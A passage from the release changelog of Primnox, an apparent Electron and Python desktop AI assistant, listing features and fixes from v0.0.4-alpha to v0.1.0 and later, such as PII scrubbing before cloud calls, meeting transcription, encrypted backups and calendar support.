- Subword tokenizer fragments are coalesced so placeholders no longer come out garbled (`§FIRSTNAME_2§§EMAIL_2§…`).
- Streaming-safe: a partial-placeholder-aware rehydrator buffers placeholders that get split across stream chunks.
- **In-chat reveal** — a DeepSeek-style collapsible "Privacy Mirror" block shows exactly what was scrubbed (original → placeholder) for each cloud message.
- `ensure_model_ready()` closes the startup race where early messages could reach the cloud before the model finished loading.

### 🎙️ Meeting Transcription & Audio Fixes
- Added mic + speaker audio capture with WASAPI loopback to ensure full meeting audio context.
- Integrated Whisper transcription directly into the pipeline with size-bounded buffer handling to prevent memory growth.
- Improved the transcription engine via a shared transcriber and scoped port-killing on exit.
- Dropped unused PortAudio DLLs (`sounddevice`) from the Windows build, relying strictly on native Windows audio handling to reduce installer size.

### 💾 Backup Import
- New **Import from File** option in Settings → Backup: restore straight from a local encrypted `.prx` file with your 12-word seed phrase — no cloud provider required.
- `POST /api/backup/import` + `backup_manager.restore_from_bytes()` reuse the existing decrypt/restore pipeline; a wrong seed phrase now surfaces a clear "Wrong seed phrase for this backup" message instead of a raw crypto error.

### 🛡️ App Security & Stability
- Prevented a path traversal vulnerability in the meeting-delete endpoints.
- Added a DNS-rebinding host guard for added local API security.
- Hardened app lifecycle: explicitly frees backend ports on launch and cleanly kills the backend process tree when the UI quits, preventing zombie processes.
- Updated Windows installer CI workflow (`build-windows.yml`) with proper caching, dependency stripping, and automated cross-repo publishing.

### 🎨 Branding
- First real Primnox app icon — monogram "P" + warm node on the dark brand tile. Multi-size `.ico` (16–256) wired into the Windows exe, taskbar, system tray, and the NSIS installer/uninstaller dialogs.

### 🧹 Housekeeping
- Added `social-automation` module.
- Stopped tracking nested `__pycache__` bytecode and broadened `.gitignore`.
- Added `chat_sessions.json`, `memory.json`, `memories.json` to `.gitignore` — personal data never committed.
- Scrubbed `chat.db` from entire git history using `git-filter-repo`.

### 🔧 Privacy Mirror — Quality Improvements
- Scrubber now loads NER model in fp32 (was fp16) — eliminates tokenizer artifacts on CPU.
- Dropped `TIME` entity type from scrubbing — timestamps are not PII and caused false positives.
- Added app-name denylist so "Primnox", "Groq", "Gemini" etc. are never replaced.
- Startup race fixed: `ensure_model_ready()` blocks the first cloud message until the PII model is fully loaded.
- Privacy Mirror now **defaults to ON** (privacy-first) — users opt out rather than opt in.

### ⚙️ Settings Redesign
- Replaced the old model dropdown with a **4-card privacy architecture selector**: Full Cloud, Privacy Mirror, Local + Cloud, Full Local.
- Each card shows a clear description of what leaves the device and what stays local.
- Vault, backup, and cleanup controls reorganised into dedicated collapsible sections.

### 🧭 Onboarding Overhaul
- Step 2 now embeds **interactive data-flow diagrams** for each privacy mode so users understand what they're choosing.
- Local LLM setup (Ollama / llama.cpp) added directly to onboarding step 2.
- Voice modes that aren't yet implemented are greyed out with a "coming soon" label.
- Local model file reader: Primnox can now read your project files via the local model without sending anything to the cloud.
- Remaining UX gaps across steps 3, 8, 11, 13 closed.

### 🔌 Port Migration
- Backend moved from port `8000` → `4009` to avoid conflicts with other common local services.
- All frontend fetch calls, WebSocket URLs, and `electron.cjs` port-kill logic updated to `4009`.

### 🖥️ Electron / App Fixes
- Fixed transparent frameless window not appearing: `openDevTools()` now fires **after** `ready-to-show`, not during load — was suppressing the event on Windows.
- Dev mode no longer kills port 4009 or spawns a duplicate Python backend — uses the already-running one.
- Version in title bar now reads from `package.json` via Vite `import.meta.env.VITE_APP_VERSION` — no more manual version string hunts.

### 📄 Open Source Docs
- Added `LICENSE` — **Business Source License 1.1**: free for non-commercial use, converts to AGPL v3 on 2029-06-30.
- Added `CONTRIBUTING.md` with contribution guidelines.
- Added `CLA.md` (Contributor License Agreement).

## v0.1.0 (2026-06-12)

### Meeting Recorder — Complete Overhaul
- Recording no longer stops when you switch windows during a call. Detection now tracks whether the meeting app/tab is still alive rather than whether it is in the foreground.
- Smarter call detection for chat apps (Discord, Teams, Slack, Skype): opening these apps without being in an active call no longer triggers recording. The recorder now requires a live UDP media stream or an active audio session before starting.
- Per-app meeting naming: Zoom strips the "Zoom Meeting" suffix; Teams parses the topic from the title bar; Discord distinguishes voice channels (`#voice-general`), DM calls (`@username`), and server calls; Google Meet replaces raw meeting codes (`abc-defg-hij`) with "Google Meet"; BigBlueButton, Jitsi, Webex, GoToMeeting, and Skype all get their own naming logic.
- Browser-based meetings (Google Meet, BBB, Jitsi) get a 5-minute grace period when you switch away from the tab, so brief window changes mid-call do not end the recording.
- `pycaw` added as a Windows-only dependency for audio session detection.

### Encrypted Cloud Backup System
- Full implementation of `backup_manager.py`: AES-256-GCM encryption, BIP-39 12-word seed phrase, PBKDF2-SHA512 key derivation, `.prx` file format.
- Providers supported: S3 (and S3-compatible: Backblaze B2, Cloudflare R2, Wasabi), Google Drive, Dropbox.
- Background scheduler auto-backs up every 24 hours.
- Restore validates the mnemonic checksum before decrypting.
- Path traversal fix on the backup delete endpoint.

### Dynamic Island Window Management
- All three window-dismiss paths now handle island mode correctly:
  - Native close button (Alt+F4, taskbar right-click): island ON folds to island pill, island OFF hides to tray and removes from taskbar.
  - Native minimize (Win+Down, taskbar button): island ON transitions to island pill immediately.
  - Custom close button in the React UI: same branching as native close.
- Previously the native minimize had no handler and the custom close button always showed the island pill regardless of the island setting.

### Bug Fixes
- `reminder_manager.py`: cancelled and fired reminders now record `fired_at` so the pruning query can actually delete them. Fixed `_db_cancel_by_index` and `_db_cancel_by_id` to write `fired_at=time.time()`.
- `backup_manager.py`: `stop_scheduler()` no longer nulls `self._thread` when the join times out, so a slow upload cannot spawn a concurrent scheduler on the next `start_scheduler()` call.
- `backup_manager.py`: `restore()` now stores the keychain key only after the payload is fully decrypted and applied, so a failed restore does not corrupt the keychain.
- `server.py`: `api_parse_nl_event` and all backup endpoints now use `asyncio.to_thread()` so blocking Python calls cannot stall the FastAPI event loop.
- `CalendarView.tsx`: `doCreate` and `doUpdate` now throw on non-OK HTTP responses instead of silently swallowing failures.
- `SummaryViews.tsx`: reminder list uses `key={r.id}` instead of `key={i}` to avoid React reconciliation bugs on delete.
- `usePrimnox.ts`: the island IPC call now skips the initial empty-settings render to avoid a false `island:set-enabled false` signal on first load.
- `event_manager.py`: `init_events_table()` now closes its DB connection in a `finally` block.

## v0.0.10 (2026-06-09)

### 🤖 Automation & System Intelligence
- Expanded `backend/automation.py` and `backend/screen_reader.py` for deeper OS-level system control.
- Upgraded `backend/feed_manager.py` to support more granular real-time event routing.
- Added strict AI prompt boundaries and refined `backend/vad_listener.py`.
- Bumped dependencies in `backend/requirements.txt` to support the new automation framework.

### 📅 Calendar
- New **Calendar** screen: month grid, week strip, day agenda with live "Now / in Nm" badges.
- `CalendarIslandSkill` wired into the Dynamic Island — upcoming events surface as ambient strips with urgency colouring.
- Settings → Calendar tab: add iCal/CalDAV providers by URL, set display colour, remove providers.
- Backend: `GET /api/calendar/events?days=N` powered by `icalendar` + `recurring-ical-events`.

### 🔬 Deep Research Engine
- Full Perplexity-style multi-round research with SSE streaming (`POST /api/research/deep`).
- `DeepResearchEngine`: plan → parallel web fetch → gap analysis → second round → optional third round → LLM synthesis.
- Three depth modes: Fast (1 round), Standard (2 rounds), Deep (3 rounds).
- Structured cited report rendered in-app with `##` headings, `**bold**`, `[n]` citation badges, bullet lists.
- Research log panel streams live status — query issued, pages reading, insights extracted.
- Stop button via `AbortController`.

### 🧠 Memory Compression
- Memories older than 7 days are automatically compressed into weekly LLM-generated summaries.
- Grouped by `(category, ISO-week)` — groups of ≥ 2 get synthesised into one dense paragraph; originals are deleted.
- `compressed` column added to the SQLite `memories` table via `ALTER TABLE` migration.
- **No auto-deletion** — memories are only deleted manually from Data Vault.

### 🎙️ Meetings Manager
- New **Recordings** screen: lists all meeting folders with date, size, file count, media files, and summary preview.
- Expand any recording to preview its summary file and audio/video contents.
- Manual delete with inline confirm/cancel — no auto-deletion until you review.
- `GET /api/meetings` and `DELETE /api/meetings/{folder_name}` backend endpoints.

### 🧹 Data Retention / Cleanup
- `cleanup_manager.py` now enforces real retention: compression pass runs before any deletion.
- Meeting auto-delete defaults to `0` (never) — opt-in only.
- `POST /api/cleanup` returns `memories_compressed`, `meetings_deleted`, `tts_deleted`.
- Settings → Security tab: "Data Retention" section explains compression behaviour, exposes meeting auto-delete control, links to Recordings screen.
- Fixed `cleanup_memories` timestamp bug — was comparing Unix floats against ISO strings, never matching.

### 🎨 UI & Font
- Switched from Inter to **Urbanist** (Google Fonts, SIL OFL) — free to publish, cleaner geometric feel.
- Dashboard redesigned: `max-w-5xl` centred layout, 7/5 column grid, redesigned activity feed rows with icon circles.
- Inline quick-add forms for tasks and reminders directly on the dashboard.
- Calendar and Recordings added to sidebar navigation.

### ⚡ Smart Paste — Global Shortcut Overhaul
- `Ctrl+Shift+P` (Windows/Linux) / `Cmd+Shift+P` (Mac) now registered as a **global shortcut** via Electron's `globalShortcut` API — fires from any app, not just when Primnox has focus.
- Smart Paste now works correctly in **Island Mode**: the island window has `focusable: false` (by design), so keyboard listeners inside React could never fire — the global shortcut bypasses this entirely.
- Clipboard is read and written in the Electron main process using `clipboard.readText()` / `clipboard.writeText()` — no browser clipboard permission needed.
- Result IPC event (`smart-paste-result`) triggers toast notification in the renderer via `preload.js`.

### 🐛 Bug Fixes & Reliability
- `socket.onmessage` wrapped in `try/catch` — malformed backend messages no longer kill the WebSocket connection.
- All `fetch()` calls in `usePrimnox` now have `AbortSignal.timeout(5000)` — a hanging backend can't freeze the UI.
- `SummariesExpanded` wrapped in `memo()` — stops the entire dashboard re-rendering on every WebSocket message.
- Dashboard polling uses exponential backoff (30s → 60s → 120s) when the backend is unreachable.
- Task and reminder add buttons now flash ✓ on success or ✗ on failure — no more silent failures.
- `handleSend` in chat restores typed text if the send request fails.
- `auto_assign_chat` now validates the LLM's returned folder ID against real IDs; strips accidental quotes; logs mismatches.
- Removed redundant nested `Array.isArray` check in `fetchNotes`.
- Onboarding Step 6 (`scanEnvironment`) now has `.catch()` — backend errors no longer trap the user at 99%.
- Fixed `cleanup_memories` using Unix float timestamps against ISO string DB column.

## v0.0.9 (2026-06-07)

### 🏝️ Native Dynamic Island
- Re-architected the Electron main process to render a transparent, floating desktop overlay window for ambient data.
- Replaces the standard UI with a "Tech-Noir" HUD displaying active tasks, flow state, and system events.
- Minimizing the main app automatically transitions Primnox into Island Mode.

### 🧬 Ambient Data Tracking
- Tracks "Flow State" duration based on app focus.
- Real-time Git Pulse (ahead/behind/uncommitted) monitoring.
- Tracks coding error streaks and resolutions natively.

### ✨ LLM Smart Paste & Error Handling
- `triggerSmartPaste`: Transform clipboard contents via LLM based on the active target application before pasting.
- `/api/error_explain`: Feed clipboard errors directly to the Dynamic Island for real-time explanations and glowing UI fixes.
- Optimized prompt parsing to gracefully handle markdown code fences in JSON responses.

### 🛠️ UX Improvements
- Removed the Groq API key prompt from the Windows `.exe` installer wizard so users can install freely.

## v0.0.8-alpha (2026-06-06)

### 🎛️ Analytical Dashboard Overhaul
- Completely redesigned the main interface into a sleek, grid-based "Tech-Noir" analytical dashboard.
- Replaced the old scrolling broadcast nodes with dedicated UI widgets: System Vitals, Note Library, Memories tracking, Live Activity Feed, Current Focus, and Recent Meetings.
- Built a new backend endpoint (`/api/system/dash/stats`) that dynamically pulls live metrics from the SQLite database.
- Added a dedicated "Dashboard" tab to the main sidebar navigation.
- Fixed a fatal React import crash caused by a missing icon.

## v0.0.6-alpha (2026-06-04)

### 🧠 Persona Overhaul
- Rewrote `system_prompts.py` — Primnox now responds as a fiercely loyal, sarcastic best friend instead of a generic chatbot.
- 6 emotion-specific prompt variants (happy, sad, angry, anxious, excited, neutral) injected dynamically.

### 🎭 Emotion & Behavior Engine
- New `emotion_agent.py` — analyzes chat history to detect user mood with >70% confidence threshold.
- `brain.py` now calls `get_adaptive_system_prompt()` to inject the detected mood into every response.

### 💬 Chat Context Menu (Right-Click)
- Fully functional right-click context menu on chat sessions: Pin, Move to Folder, Auto-assign, Delete.
- Fixed portal rendering so the menu appears at the cursor position (not offset by parent CSS transforms).
- Pin/Delete/Move actions now call the backend and refresh the session list in real-time.

### 🗑️ Memory Wipe on Delete
- Deleting a chat session now also purges all associated memories from the semantic memory store via `delete_memories_by_session()`.

### 🔗 Chat Referencing (`#session_id`)
- Type `#` followed by a 6-char hex session ID in any message to inject that conversation's history into the system prompt.
- Capped at 20 messages per reference to prevent token overflow.

### 📝 Notion-Style Notes Editor
- Redesigned notes editor to match Notion's centered, full-width layout.
- Full black canvas background — no grey container boxes.
- Responsive padding scales gracefully across screen sizes.
- BlockNote editor background forced transparent for seamless integration.
- Content area dynamically expands to fill the entire horizontal space when the right panel is collapsed.

### 📋 Note Context Panel
- Added a collapsible right-side context details panel displaying properties (date, project, ID, pin state), real-time document stats (word count, character count, lines, read time), an interactive table of contents/outline, and quick action options (Ask AI, Export, Delete).

### 📌 Notes Pinning & Folder Filtering
- Notes can now be pinned (persisted to database).
- Sidebar filters notes by workspace/project dynamically.
- Research view now correctly filters files by folder.

### 📊 Learning Profiler
- New `profiler.py` — reads `settings.json`, prompts the LLM to analyze user behavior, and updates the `onboarding_profile` field.
- Accessible via `/api/profile/analyze` endpoint.

### 🐛 Critical Fixes
- Fixed `sqlite3.Row.get()` crash in `notes_manager.py` that was silently 500'ing every GET `/notes` call.
- Fixed `Ctrl+N` (new page) shortcut — stale React closure prevented it from firing.
- Fixed duplicate "Archive" buttons appearing in the chat sidebar.
- Fixed auto-save race condition: switches between pages now cancel the active debounced auto-save timer and capture the note ID at edit time to prevent cross-file overrides.
- Fixed auto-updater connection issues: updated GitHub publish configuration in `package.json` to `private: false` to allow token-free queries for public release assets.
- Added developer-mode auto-updater configuration (`dev-app-update.yml`) and detailed main-process logging redirecting to `%APPDATA%/Primnox/updater.log`.

### ⌨️ Keyboard Shortcuts
- Added `Ctrl+=` / `Ctrl+-` / `Ctrl+0` zoom controls in Electron (frameless window strips default browser zoom).
- Key matching now case-insensitive (works with CapsLock on).

### 🎨 UI Polish Pass
- Standardized glassmorphism across all panels (`bg-zinc-950/80 backdrop-blur-2xl`).
- Fixed micro-typography scale (bumped `text-[9px]` → `text-[10px]`, reduced extreme tracking).
- Improved custom scrollbar styling.
- Cleaned up all unused TypeScript imports (zero compile errors).

---

## v0.0.5-alpha (2026-06-04)

### 🔍 Unlimited Web Search
- Replaced Tavily (API key required) with **DuckDuckGo** via the `ddgs` library.
- No API key needed. No rate limits. Unlimited searches out of the box.

### 🎙️ Microphone Disconnected
- Removed the microphone toggle from the header bar and Dynamic Island.
- VAD (Voice Activity Detection) listener is fully disabled — Primnox never touches your mic.

### 🛠️ Onboarding Now Actually Works
- All onboarding steps now **persist your choices** to settings instead of being cosmetic placeholders:
  - Permissions (Step 4)
  - Voice & Interaction Mode (Step 5)
  - User Profile Scan (Step 7)
  - Memory Mode (Step 9)
  - Personalization Options (Step 10)
  - Workspace Names (Step 11)

### 🧹 Code Cleanup
- Fixed all TypeScript compilation errors (zero errors).
- Removed unused imports across `App.tsx`, `DynamicIsland.tsx`, `Layout.tsx`, `TitleBar.tsx`.
- Updated Llama model label from "Llama 3" → "Llama 3.3" in Settings UI.

### 🔄 Auto-Updater
- Fixed target repository name (`primox_extension`) for GitHub releases.
- This is the first release that can be delivered via the built-in auto-updater.

---

## v0.0.4-alpha (2026-06-03)

### Initial Release
- Primnox desktop app with Electron + Python backend.
- AI chat with streaming responses (Groq / OpenAI / Anthropic).
- Dynamic Island UI with status indicators.
- Onboarding flow with Groq API key validation.
- Notes editor with BlockNote integration.
- Research view placeholder.
- Meeting recorder (system audio capture via WASAPI).
- Memory system with semantic search.
- Screen reader and vision tools.
- Feedback loop system.
- Auto-updater infrastructure.
